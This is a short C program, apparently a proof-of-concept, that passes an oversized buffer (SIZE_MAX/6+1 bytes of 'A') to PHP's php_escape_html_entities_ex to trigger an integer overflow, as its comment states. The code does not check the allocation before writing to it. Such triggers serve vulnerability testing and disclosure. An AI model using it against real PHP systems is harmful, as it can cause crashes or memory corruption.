#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int main() {
    char *output;
    size_t output_len;
    
    // This input is designed to trigger the integer overflow
    size_t large_input_size = SIZE_MAX / 6 + 1; // Exceeding safe limit
    char *large_input = (char *)malloc(large_input_size);
    memset(large_input, 'A', large_input_size - 1);
    large_input[large_input_size - 1] = '\0';

    php_escape_html_entities_ex(large_input, &output, &output_len);
    
    free(large_input);
    free(output);
    return 0;
}
